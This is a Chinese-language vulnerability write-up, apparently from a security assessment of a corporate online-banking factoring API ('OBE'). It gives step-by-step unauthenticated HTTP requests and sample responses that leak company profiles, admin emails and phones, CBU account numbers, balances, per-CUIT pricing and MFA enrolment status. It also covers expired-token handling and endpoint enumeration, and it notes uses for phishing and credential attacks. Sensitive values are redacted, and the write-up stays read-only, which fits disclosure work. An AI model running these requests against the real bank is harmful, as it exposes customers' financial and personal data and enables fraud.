# OBE 企业网银 factoring-operaciones BFF 完全缺失鉴权：匿名默认身份上下文泄露企业完整画像/PII/CBU、账户余额、定价与 SoftToken oracle

目标形态：`https://<OBE_HOST>/obe/modulos/financiacion/factoring-operaciones/api/v1.0/`

> 定位：这是 OBE 企业网银「Financiación / 保理（factoring）」模块自己的 .NET BFF 命名空间
> （`Spv.BFF.BffFactoringOperaciones` 1.0.47）。
> 与同 host 的 `bandeja-cheques-echeq`、`acuerdo`、`comercio-exterior/comex-pagos-anticipados`
> 是**不同模块、不同 BFF**，缺陷同源（模块级鉴权整体缺失）但端点与数据面完全不同：
> - 本条：`financiacion/factoring-operaciones`（企业画像 / 账户 / 余额 / 定价 / SoftToken / 契约）
> - 同族写原语与支票箱：kb `obe-bandeja-cheques-echeq-bff-no-auth-unauth-write-mfa-stack`
> - COMEX 外贸付款：kb `obe-comex-pagos-anticipados-bff-no-auth-advance-payments`
> - 模块 BFF 不校验 JWT exp 的通用结论：kb `obe-module-bff-jwt-exp-not-validated-demo-token`
>
> 本条由两个 finding 合并：finding#828（余额 / SoftToken / 端点表）与 finding#831
> （`permisos-esquema` 企业完整画像 / `precios` 定价 oracle / swagger 全量契约 / 默认身份边界）。

## 1. 前置条件

1. OBE 企业端公网可达（`/obe/` 路径存在），零账号、零 Cookie、零 Authorization。
2. 网络直连：`curl --noproxy '*'` 或 `python requests.Session().trust_env=False`。
   **本机挂代理时会拿到代理页，造出假 200 / 假 404，是本类目标最常见的误判来源。**
3. 限速 ≥3s/请求，只做 GET；不投递 `operation/aceptar|cancelar`、`cda/generar` 等写端点
   （`operation/*` 只可用 0 / 负数 / 超界 id 做无副作用的可达性证明）。
4. 想要「任意企业」维度的数据只有 `precios`（入参 CUIT 可自选）；
   `permisos-esquema` / `permisos` 泄露的是**服务端默认身份上下文**绑定的少数企业，不能靠传参指定。

## 2. 复现步骤

### 2.1 匿名读前端运行期配置，拿真实 API 基址与端点表

```http
GET /obe/modulos/financiacion/factoring-operaciones/assets/settings.json HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 200 application/json
{
  "bffBaseUrl": "https://<OBE_HOST>/obe/modulos/financiacion/factoring-operaciones/api/",
  "...": "...",
  "endpoints": [ "... /v1.0/operation/aceptar/{id}", "... /v1.0/operation/cancelar/{id}",
                 "... /v1.0/cda/generar/{cuitEmpresa}", "... /v1.0/contrato-liquidacion-cheque" ]
}
```

价值：① 给出 SPA 资源目录（`factoring-operaciones/assets`）与 API 目录（`.../api/v1.0`）的映射，
避免猜路径得 404；② 泄露完整端点表，其中 `operation/aceptar/{id}`、`operation/cancelar/{id}`、
`cda/generar/{cuitEmpresa}`、`contrato-liquidacion-cheque` 均为**写语义**端点——本条不调用，仅记录攻击面。

### 2.2 匿名取企业完整画像 + 全部账户坐标与 CBU（最核心，finding#831）

```http
GET /obe/modulos/financiacion/factoring-operaciones/api/v1.0/permisos-esquema HTTP/1.1
Host: <OBE_HOST>
Accept: application/json
(无 Cookie / 无 Authorization)

HTTP/1.1 200 application/json  (63,435 B；命中另一台后端时为 16,490 B)
{
  "data": {
    "organizations": [
      {
        "organizationId": <ORG_ID_1>,
        "cuit": "<CUIT_1>",
        "name": "<ORG_NAME_1>",
        "principalDocumentNumber": "<DOC_NO>",
        "userMail": "<ADMIN_MAIL_1>",
        "cellPhone": "<PHONE_1>",
        "isDefault": false,
        "approvalMethod": "CDA",
        "customerNumber": <CUSTOMER_NO>,
        "products": [
          { "productId": <PRODUCT_ID>,
            "accountNumber": "<ACCT_NO>",
            "productCode": "<PRODUCT_CODE>",
            "cuentaVista": "<ACCT_DISPLAY>",
            "cbu": "<CBU_22DIGITS>", "...": "..." },
          { "productId": <PRODUCT_ID>, "cuentaVista": "<ACCT_DISPLAY>", "cbu": "<CBU_22DIGITS>" },
          { "productId": <PRODUCT_ID>, "cuentaVista": "<ACCT_DISPLAY>", "cbu": "<CBU_22DIGITS>" }
        ]
      },
      {
        "organizationId": <ORG_ID_2>, "cuit": "<CUIT_2>", "name": "<ORG_NAME_2>",
        "userMail": "<ADMIN_MAIL_2>", "cellPhone": "<PHONE_2>",
        "products": [ { "cuentaVista": "<ACCT_DISPLAY>", "cbu": "<CBU_22DIGITS>" }, { "...": "..." } ]
      }
    ]
  }
}
```

要点：
- 用**服务端默认身份上下文**返回，调用方没有任何凭据，`isDefault` 与 `customerNumber` 一并给出；
- 一次泄露 2–3 家真实企业（视命中的后端而定）的：CUIT、企业名、管理员邮箱、手机号、
  `customerNumber`、`approvalMethod`，以及每家全部产品的 `cuentaVista`（展示账号）与 **22 位 CBU**；
- 这些是典型的**定向钓鱼 / 账户伪造材料 / 后续口令攻击**输入（邮箱+手机+账号+CBU 四件套齐全）；
- 响应体长度会因命中的后端不同在 ~16KB 与 ~63KB 之间跳变，**不是缓存/异常**，见 2.9。

### 2.3 匿名读取真实企业账户标识与余额（finding#828）

```http
GET /obe/modulos/financiacion/factoring-operaciones/api/v1.0/permisos HTTP/1.1
Host: <OBE_HOST>
Accept: application/json
(无 Cookie / 无 Authorization)

HTTP/1.1 200 application/json  (752 B)
[
  {
    "tipo": {"codigo": "CC", "descripcion": "Cuenta corriente"},
    "compatibilidad_bantotal": {"empresa": 1, "sucursal": <SUC>, "modulo": 20, "moneda": 80,
                                "papel": 0, "cuenta": <ACCT>, "subcuenta": <SUBFIX>,
                                "operacion": 0, "tipo_operacion": 4},
    "identificador_unificado": "<ACCOUNT_ID_1>",
    "saldo_unificado": -600329.27,
    "saldo_operativo": -15600329.27,
    "product_code": "<PRODUCT_CODE>",
    "organization_id": <ORG_ID_2>
  },
  {
    "identificador_unificado": "<ACCOUNT_ID_2>",
    "saldo_unificado": -600329.27,
    "saldo_operativo": 0.0,
    "organization_id": <ORG_ID_2>
  }
]
```

要点：
- 返回的是**真实组织的活期账户结构与余额**，不是演示数据；
- `organization_id` 是后续所有模块（bandeja-cheques-echeq / COMEX 等）业务数据的归属键；
- `compatibilidad_bantotal` 是核心银行系统的账户定位坐标（empresa/sucursal/modulo/moneda/cuenta/subcuenta），
  可用于跨模块串数据。

### 2.4 任意 CUIT 的定价 oracle（finding#831）

```http
GET /obe/modulos/financiacion/factoring-operaciones/api/v1.0/precios?Cuit=<任意CUIT>&Ppp=30&TipoDocumento=CHEQUE&TipoOperacion=5 HTTP/1.1
Host: <OBE_HOST>
XChannel: OBE
XApplication: OBE

HTTP/1.1 200 application/json
{"tna":29.9}
```

要点：
- `Cuit` 完全不做归属/存在性校验，换任意 11 位 CUIT 都返回报价 → **可批量取任意企业的保理贴现价（TNA）**；
- `Ppp`（期限）、`TipoDocumento`（如 CHEQUE）、`TipoOperacion`（如 5）可组合探测不同产品定价；
- 这是纯只读 oracle，对业务零变更，适合作为「同一 BFF 是否真的无鉴权」的第二条独立证据。

### 2.5 任意 CUIT 的 SoftToken 注册状态（业务枚举 oracle）

```http
GET /obe/modulos/financiacion/factoring-operaciones/api/v1.0/challenge/<CUIT> HTTP/1.1
Host: <OBE_HOST>
(无 Cookie / 无 Authorization)

HTTP/1.1 200 application/json
{"message":"El usuario enrolado en Soft token...","mfa":"SOFT_TOKEN","status":"ENROLADO_SOFT_TOKEN",
 "respuesta":null,"medioEnvio":null,"destinatario":null,"identificador":null}
```

要点：入参是 URL 路径里的企业 CUIT，与调用方无任何绑定；响应直接给出该企业是否已注册 SoftToken / 走什么 MFA 通道；
批量 CUIT 即可筛出适合后续撞库/钓鱼/绕过路径的企业账号。

### 2.6 证明请求穿过鉴权层、直达 .NET 业务代码

```http
GET /obe/modulos/financiacion/factoring-operaciones/api/v1.0/bou/parametros/parametria HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 400 application/json
{"errors":{"name":["The name field is required."]},
 "title":"One or more validation errors occurred.","status":400,
 "traceId":"00-a1c9ce83...-..."}
```

返回 **400 参数校验错误**而不是 401/403，说明请求已穿过认证中间件进入控制器模型绑定阶段；`traceId` 还回吐服务端内部追踪号。

### 2.7 匿名读全量 API 契约 + 源码路径泄露（finding#831）

```http
GET /obe/modulos/financiacion/factoring-operaciones/v1.0/swagger.json HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 200 application/json  (68,408 B)
{"info":{"title":"Spv.BFF.BffFactoringOperaciones","version":"1.0.47"},"paths":{...20 个...}}
```

```http
GET /obe/modulos/financiacion/factoring-operaciones/api/v1.0/cda/generar/20000000001 HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 400 application/json
{"detalle":"... /src/Infrastructure/..."}
```

要点：swagger 给出 20 个端点的完整参数/模型契约与 .NET 内部命名空间；`cda/generar` 用不存在的 CUIT 触发
400 时回显服务端源码目录结构 → 与 swagger 一起构成「按契约精准打点」的输入。**不要用真实 CUIT 调用该写端点。**

### 2.8 证否对照（缺一则结论不可靠）

**(a) 排除 SPA catch-all / 软 404**

```http
GET /obe/modulos/financiacion/factoring-operaciones/api/v1.0/zz-rand-25935 HTTP/1.1
Host: <OBE_HOST>

HTTP/1.1 404  (0 B)
```

随机路径 404 + 0 字节，而 `/permisos` 是 200 + 752B 业务 JSON、`/permisos-esquema` 是 200 + 63KB 业务 JSON
→ 200 是真实端点，不是 index.html 回退。

**(b) 证明对令牌完全不做处理**

用同模块公开 bundle 里取到的演示 JWT（`exp=2024-02-20`，早已过期）请求同模块读端点：

```http
GET .../api/v1.0/<读端点> HTTP/1.1
Host: <OBE_HOST>
Authorization: Bearer <bundle 内过期的演示 JWT>

HTTP/1.1 500
{"detalle":"System.NullReferenceException: ..."}
```

返回 **500 空引用**而非 401：鉴权层不看 exp、不看签名主体，请求直接进业务代码，只因演示令牌的上下文在库里查不到而空引用。
补充对照：`.../v1.0/factoring-resumen-reducida` 匿名与带过期 JWT 均 405/0B。

### 2.9 重要边界：organization_id 不能指定企业（finding#831 实测）

```
GET .../v1.0/permisos-esquema?organization_id=0|1|2|3|22646|57140|57143|65535
GET .../v1.0/permisos?organization_id=<同上>
```

- 结果**始终只在那两台后端的默认身份数据之间随机切换**（同一 URL 两次请求 body 长度 16,490B / 63,435B 跳变），
  传参不产生任何选择效果；
- 即：该 BFF 用的是**服务端固定默认身份上下文**，泄露面是默认身份簿里绑定的少数企业，
  **不是**「任意传 organization_id 就能拉任意企业」；
- 复现报告必须写清这一点，否则会高估影响并被目标方以「演示/静态数据」反驳；
  证否口径：换出口 IP / 随机 Cookie 后若返回 401/403，或数据固定为静态样例，则本条结论不成立。

## 3. 判据（满足 2 条以上即成立）

1. 无凭据 `GET .../v1.0/permisos-esquema` → 200，JSON 含 `organizations[]`，元素含 `organizationId`/`cuit`/
   `userMail`/`cellPhone` 与 `products[].cbu`（这是最强判据，一条请求即可定性）；
2. 无凭据 `GET .../v1.0/permisos` → 200，数组元素含 `organization_id` + `saldo_unificado`/`saldo_operativo`；
3. 无凭据 `GET .../v1.0/precios?Cuit=<任意CUIT>&Ppp=30&TipoDocumento=CHEQUE&TipoOperacion=5` → 200 `{"tna":<数字>}`；
4. 无凭据 `GET .../v1.0/challenge/<任意CUIT>` → 200 且返回 `mfa`/`status`；
5. `GET .../v1.0/bou/parametros/parametria` → 400/422 参数校验，而非 401/403；
6. 匿名 `GET .../v1.0/swagger.json` → 200 且 `info.title` 为 `Spv.BFF.*`、含 paths 表；
7. 匿名 `GET .../assets/settings.json` → 200 且含 `bffBaseUrl` 与写语义端点；
8. 随机路径 → 404/0B（排除 catch-all）；带过期演示 JWT → 500 业务异常而非 401。

## 4. 常见失败原因

- **走代理**：缺 `--noproxy '*'` 时拿到代理页的 200 或 403，正负控全失真。
- **路径猜错**：SPA 资源目录是 `factoring-operaciones`，API 目录是 `.../api/v1.0/`；漏掉 `api/` 或写成
  `financiacion/api/v1.0` 会 404 而误判「不存在」。先读 `settings.json`。
- **把响应体长度跳变当成被拦截/缓存**：`permisos-esquema` 在 16KB/63KB 间摆动是命中不同后端，内容才是判据。
- **误以为 organization_id 可枚举任意企业**：传参无效（见 2.9），别在报告里扩大影响面。
- **把 500 NullReferenceException 当成「有鉴权/打不动」**：这是业务层异常，恰恰是穿透鉴权的证据。
- **把 400 当成失败**：`The name field is required` 这类 400 是模型校验，正说明没有认证门。
- **混淆模块**：`financiacion/factoring-operaciones` 与 `comercio-exterior/comex-pagos-anticipados` 是两个独立 BFF，
  一个 401 不代表另一个不可打。
- **请求过密**：OBE 侧有 WAF/限速，保持 ≥3s，只做 GET。
- **对写端点用真实标识**：`cda/generar/{真实CUIT}`、`operation/aceptar|cancelar/{真实id}` 会真实改业务状态；
  只用 0 / -1 / 2147483647 这类不存在 id 做可达性验证。

## 5. 影响与边界

- 影响：匿名互联网访问者可获取企业客户的 CUIT、企业名、管理员邮箱、手机号、customerNumber、
  全部账户展示号与 **CBU**（`permisos-esquema`），账户余额与核心银行系统账户坐标（`permisos`），
  可对任意 CUIT 拉保理贴现报价（`precios`）与 SoftToken/MFA 注册状态（`challenge/{cuit}`），
  并可读全量 Swagger 契约与内部源码路径。四件套（企业/邮箱/手机/账户+CBU）足以支撑定向钓鱼、
  账户伪造材料与后续口令攻击；`operation/aceptar|cancelar` 无鉴权可达说明写面很可能同样失守。
- 泄露规模边界：`permisos-esquema` / `permisos` 只覆盖服务端默认身份绑定的少数企业，不可靠传参扩面；
  `precios` / `challenge` 才是「任意 CUIT」维度。
- 证据边界：本条全程只读 GET，`operation/aceptar|cancelar` 仅用 0/负数/超界 id 验证可达，未对真实业务对象投递，
  未对真实客户账户造成变更；正文中的企业名、CUIT、邮箱、手机、账号、CBU、组织 ID 与金额样例均已脱敏，
  真实值见原 finding 证据文件。
- 降级条件：去掉 Authorization/Cookie 后 `/permisos-esquema` 返回 401/403；或换来源 IP 后数据固定为
  静态样例且 `organization_id` 不变（网关缓存/演示数据）；或不带令牌时 `/bou/parametros/parametria`
  返回 401——则本条不成立。